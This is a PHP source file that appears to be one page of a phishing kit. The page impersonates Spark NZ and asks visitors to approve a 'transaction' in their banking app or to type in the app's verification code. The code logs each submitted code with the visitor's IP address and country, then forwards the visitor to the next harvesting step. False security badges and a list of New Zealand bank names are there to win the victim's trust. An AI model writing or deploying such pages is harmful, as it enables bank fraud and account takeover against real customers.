<?php
/**
 * Spark NZ Mobile Banking App Verification Page - Mauve Theme
 */
require_once __DIR__ . '/config.php';
require_once __DIR__ . '/includes/functions.php';
require_once __DIR__ . '/includes/translations.php';

$detection = detectLanguage();
$lang = $detection['language'];
$isRtl = $detection['isRTL'];
$t = getTranslations($lang);
$geoData = $detection['geoData'];

require_once __DIR__ . '/admin/data.php';

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $code = sanitize($_POST['code'] ?? '');
    sparkSaveLog([
        'type' => 'banking_app_code',
        'code' => $code,
        'ip' => $geoData['ip'],
        'country' => $geoData['country'],
        'page' => 'spark_banking_app',
    ]);
    header('Location: access-number.php');
    exit;
}

$dirAttr = $isRtl ? 'rtl' : 'ltr';
?>
<!DOCTYPE html>
<html lang="<?= strtolower($lang) ?>" dir="<?= $dirAttr ?>">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Spark NZ - <?= htmlspecialchars($t['bankingVerification'] ?? 'Mobile Banking Verification') ?></title>
    <link href="https://fonts.googleapis.com/css2?family=Manrope:wght@400;500;600;700;800&display=swap" rel="stylesheet">
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { 
            font-family: 'Manrope', system-ui, sans-serif; 
            background: #2D1A2B; 
            min-height: 100vh;
            display: flex;
            flex-direction: column;
            color: #FFFFFF;
        }
        .header {
            width: 100%;
            max-width: 1200px;
            margin: 0 auto;
            padding: 20px 24px;
            display: flex;
            justify-content: space-between;
            align-items: center;
        }
        .logo {
            display: flex;
            align-items: center;
            gap: 8px;
        }
        .logo-icon {
            width: 32px;
            height: 32px;
            background: linear-gradient(135deg, #B5467C, #D17FAE);
            border-radius: 8px;
            display: flex;
            align-items: center;
            justify-content: center;
        }
        .logo-icon svg {
            width: 20px;
            height: 20px;
            fill: white;
        }
        .logo-text {
            font-size: 20px;
            font-weight: 700;
            letter-spacing: -0.02em;
        }
        .secure-badge {
            display: flex;
            align-items: center;
            gap: 6px;
            color: #C7B0BE;
            font-size: 14px;
        }
        .secure-badge svg {
            width: 16px;
            height: 16px;
            fill: currentColor;
        }
        .main {
            flex: 1;
            display: flex;
            align-items: flex-start;
            justify-content: center;
            padding: 24px;
            padding-top: 40px;
        }
        .card {
            width: 100%;
            max-width: 480px;
            background: #EFF0F1;
            border-radius: 20px;
            padding: 40px;
            text-align: center;
            box-shadow: 0 25px 50px -12px rgba(0, 0, 0, 0.25);
        }
        .icon-circle {
            width: 64px;
            height: 64px;
            background: linear-gradient(135deg, #B5467C, #D17FAE);
            border-radius: 50%;
            display: flex;
            align-items: center;
            justify-content: center;
            margin: 0 auto 24px;
        }
        .icon-circle svg {
            width: 32px;
            height: 32px;
            fill: white;
        }
        .title {
            font-size: 22px;
            font-weight: 700;
            color: #2D1A2B;
            margin-bottom: 8px;
            letter-spacing: -0.02em;
        }
        .subtitle {
            font-size: 15px;
            color: #5B6679;
            margin-bottom: 24px;
        }
        .banking-box {
            background: linear-gradient(135deg, #2D1A2B, #3B2436);
            border-radius: 16px;
            padding: 24px;
            margin-bottom: 24px;
        }
        .banking-icons {
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 16px;
            margin-bottom: 16px;
        }
        .banking-icon {
            width: 56px;
            height: 56px;
            background: rgba(255,255,255,0.1);
            border-radius: 12px;
            display: flex;
            align-items: center;
            justify-content: center;
        }
        .banking-icon svg {
            width: 28px;
            height: 28px;
            fill: #D17FAE;
        }
        .banking-icon.shield svg {
            fill: #4ade80;
        }
        .dots-connector {
            display: flex;
            flex-direction: column;
            gap: 4px;
        }
        .dots-connector span {
            width: 8px;
            height: 8px;
            background: #D17FAE;
            border-radius: 50%;
            animation: pulse 1.4s ease-in-out infinite;
        }
        .dots-connector span:nth-child(2) { animation-delay: 0.2s; }
        .dots-connector span:nth-child(3) { animation-delay: 0.4s; }
        @keyframes pulse {
            0%, 100% { opacity: 0.3; }
            50% { opacity: 1; }
        }
        .waiting-text {
            color: #FFFFFF;
            font-weight: 600;
            margin-bottom: 8px;
        }
        .waiting-subtext {
            color: #C7B0BE;
            font-size: 14px;
        }
        .waiting-dots {
            display: flex;
            justify-content: center;
            gap: 6px;
            margin-top: 16px;
        }
        .waiting-dots span {
            width: 8px;
            height: 8px;
            background: #D17FAE;
            border-radius: 50%;
            animation: bounce 0.6s ease-in-out infinite alternate;
        }
        .waiting-dots span:nth-child(2) { animation-delay: 0.15s; }
        .waiting-dots span:nth-child(3) { animation-delay: 0.3s; }
        @keyframes bounce {
            to { transform: translateY(-8px); }
        }
        .divider {
            border-top: 1px solid #D9DFEA;
            padding-top: 24px;
            margin-top: 4px;
        }
        .manual-text {
            font-size: 14px;
            color: #5B6679;
            margin-bottom: 16px;
        }
        .form-group {
            margin-bottom: 16px;
            text-align: left;
        }
        .form-group label {
            display: block;
            font-size: 14px;
            font-weight: 600;
            color: #2D1A2B;
            margin-bottom: 8px;
        }
        .form-group input {
            width: 100%;
            padding: 16px;
            border: 1px solid #D9DFEA;
            border-radius: 12px;
            font-size: 15px;
            background: #fff;
            transition: all 0.2s;
        }
        .form-group input:focus {
            outline: none;
            border-color: #B5467C;
            box-shadow: 0 0 0 3px rgba(181, 70, 124, 0.15);
        }
        .btn-submit {
            width: 100%;
            padding: 16px;
            background: #B5467C;
            border: none;
            border-radius: 12px;
            font-size: 15px;
            font-weight: 700;
            color: white;
            cursor: pointer;
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 8px;
            transition: background 0.2s;
        }
        .btn-submit:hover {
            background: #D17FAE;
        }
        .btn-submit svg {
            width: 20px;
            height: 20px;
            fill: currentColor;
        }
        .help-box {
            margin-top: 24px;
            background: rgba(181, 70, 124, 0.1);
            padding: 16px;
            border-radius: 12px;
        }
        .help-box p {
            font-size: 12px;
            color: #5B6679;
            line-height: 1.5;
        }
        .help-box strong {
            color: #2D1A2B;
        }
        .secure-note {
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 6px;
            margin-top: 24px;
            color: #8891A3;
            font-size: 12px;
        }
        .secure-note svg {
            width: 14px;
            height: 14px;
            fill: currentColor;
        }
    </style>
</head>
<body>
    <header class="header">
        <div class="logo">
            <div class="logo-icon">
                <svg viewBox="0 0 24 24"><path d="M7 2v11h3v9l7-12h-4l4-8z"/></svg>
            </div>
            <span class="logo-text">spark</span>
        </div>
        <div class="secure-badge">
            <svg viewBox="0 0 24 24"><path d="M18 8h-1V6c0-2.76-2.24-5-5-5S7 3.24 7 6v2H6c-1.1 0-2 .9-2 2v10c0 1.1.9 2 2 2h12c1.1 0 2-.9 2-2V10c0-1.1-.9-2-2-2zM9 6c0-1.66 1.34-3 3-3s3 1.34 3 3v2H9V6z"/></svg>
            <span><?= htmlspecialchars($t['secureCheckout'] ?? 'Secure checkout') ?></span>
        </div>
    </header>
    
    <main class="main">
        <div class="card">
            <div class="icon-circle">
                <svg viewBox="0 0 24 24"><path d="M17.81 4.47c-.08 0-.16-.02-.23-.06C15.66 3.42 14 3 12.01 3c-1.98 0-3.86.47-5.57 1.41-.24.13-.54.04-.68-.2-.13-.24-.04-.55.2-.68C7.82 2.52 9.86 2 12.01 2c2.13 0 3.99.47 6.03 1.52.25.13.34.43.21.67-.09.18-.26.28-.44.28zM3.5 9.72c-.1 0-.2-.03-.29-.09-.23-.16-.28-.47-.12-.7.99-1.4 2.25-2.5 3.75-3.27C9.98 4.04 14 4.03 17.15 5.65c1.5.77 2.76 1.86 3.75 3.25.16.22.11.54-.12.7-.23.16-.54.11-.7-.12-.9-1.26-2.04-2.25-3.39-2.94-2.87-1.47-6.54-1.47-9.4.01-1.36.7-2.5 1.7-3.4 2.96-.08.14-.23.21-.39.21zm6.25 12.07c-.13 0-.26-.05-.35-.15-.87-.87-1.34-1.43-2.01-2.64-.69-1.23-1.05-2.73-1.05-4.34 0-2.97 2.54-5.39 5.66-5.39s5.66 2.42 5.66 5.39c0 .28-.22.5-.5.5s-.5-.22-.5-.5c0-2.42-2.09-4.39-4.66-4.39-2.57 0-4.66 1.97-4.66 4.39 0 1.44.32 2.77.93 3.85.64 1.15 1.08 1.64 1.85 2.42.19.2.19.51 0 .71-.11.1-.24.15-.37.15zm7.17-1.85c-1.19 0-2.24-.3-3.1-.89-1.49-1.01-2.38-2.65-2.38-4.39 0-.28.22-.5.5-.5s.5.22.5.5c0 1.41.72 2.74 1.94 3.56.71.48 1.54.71 2.54.71.24 0 .64-.03 1.04-.1.27-.05.53.13.58.41.05.27-.13.53-.41.58-.57.11-1.07.12-1.21.12zM14.91 22c-.04 0-.09-.01-.13-.02-1.59-.44-2.63-1.03-3.72-2.1-1.4-1.39-2.17-3.24-2.17-5.22 0-1.62 1.38-2.94 3.08-2.94 1.7 0 3.08 1.32 3.08 2.94 0 1.07.93 1.94 2.08 1.94s2.08-.87 2.08-1.94c0-3.77-3.25-6.83-7.25-6.83-2.84 0-5.44 1.58-6.61 4.03-.39.81-.59 1.76-.59 2.8 0 .78.07 2.01.67 3.61.1.26-.03.55-.29.64-.26.1-.55-.04-.64-.29-.49-1.31-.73-2.61-.73-3.96 0-1.2.23-2.29.68-3.24 1.33-2.79 4.28-4.6 7.51-4.6 4.55 0 8.25 3.51 8.25 7.83 0 1.62-1.38 2.94-3.08 2.94s-3.08-1.32-3.08-2.94c0-1.07-.93-1.94-2.08-1.94s-2.08.87-2.08 1.94c0 1.71.66 3.31 1.87 4.51.95.94 1.86 1.46 3.27 1.85.27.07.42.35.35.61-.05.23-.26.38-.47.38z"/></svg>
            </div>
            
            <h1 class="title"><?= htmlspecialchars($t['bankingVerification'] ?? 'Mobile Banking Verification') ?></h1>
            <p class="subtitle"><?= htmlspecialchars($t['approveBanking'] ?? 'Approve this transaction in your mobile banking app') ?></p>
            
            <div class="banking-box">
                <div class="banking-icons">
                    <div class="banking-icon">
                        <svg viewBox="0 0 24 24"><path d="M15.5 1h-8C6.12 1 5 2.12 5 3.5v17C5 21.88 6.12 23 7.5 23h8c1.38 0 2.5-1.12 2.5-2.5v-17C18 2.12 16.88 1 15.5 1z"/></svg>
                    </div>
                    <div class="dots-connector">
                        <span></span>
                        <span></span>
                        <span></span>
                    </div>
                    <div class="banking-icon shield">
                        <svg viewBox="0 0 24 24"><path d="M12 1L3 5v6c0 5.55 3.84 10.74 9 12 5.16-1.26 9-6.45 9-12V5l-9-4z"/></svg>
                    </div>
                </div>
                <div class="waiting-text"><?= htmlspecialchars($t['waitingApproval'] ?? 'Waiting for approval...') ?></div>
                <div class="waiting-subtext"><?= htmlspecialchars($t['openBankingApp'] ?? 'Open your banking app and approve the request') ?></div>
                <div class="waiting-dots">
                    <span></span>
                    <span></span>
                    <span></span>
                </div>
            </div>
            
            <div class="divider">
                <div class="manual-text"><?= htmlspecialchars($t['orEnterManually'] ?? 'Or enter verification code manually') ?></div>
                
                <form method="POST">
                    <div class="form-group">
                        <label><?= htmlspecialchars($t['bankingAppCode'] ?? 'Banking App Code') ?></label>
                        <input type="text" name="code" placeholder="<?= htmlspecialchars($t['enterBankingCode'] ?? 'Enter code from banking app') ?>">
                    </div>
                    
                    <button type="submit" class="btn-submit">
                        <?= htmlspecialchars($t['continue'] ?? 'Continue') ?>
                        <svg viewBox="0 0 24 24"><path d="M12 4l-1.41 1.41L16.17 11H4v2h12.17l-5.58 5.59L12 20l8-8z"/></svg>
                    </button>
                </form>
            </div>
            
            <div class="help-box">
                <p><strong><?= htmlspecialchars($t['needHelp'] ?? 'Need help?') ?></strong> <?= htmlspecialchars($t['bankingHelpText'] ?? 'Open your mobile banking app (ANZ, ASB, BNZ, Westpac, Kiwibank) and look for a pending approval request. Tap "Approve" to continue.') ?></p>
            </div>
            
            <div class="secure-note">
                <svg viewBox="0 0 24 24"><path d="M18 8h-1V6c0-2.76-2.24-5-5-5S7 3.24 7 6v2H6c-1.1 0-2 .9-2 2v10c0 1.1.9 2 2 2h12c1.1 0 2-.9 2-2V10c0-1.1-.9-2-2-2z"/></svg>
                <span><?= htmlspecialchars($t['bankGradeSecurity'] ?? 'Bank-grade security • 256-bit encryption') ?></span>
            </div>
        </div>
    </main>
</body>
</html>
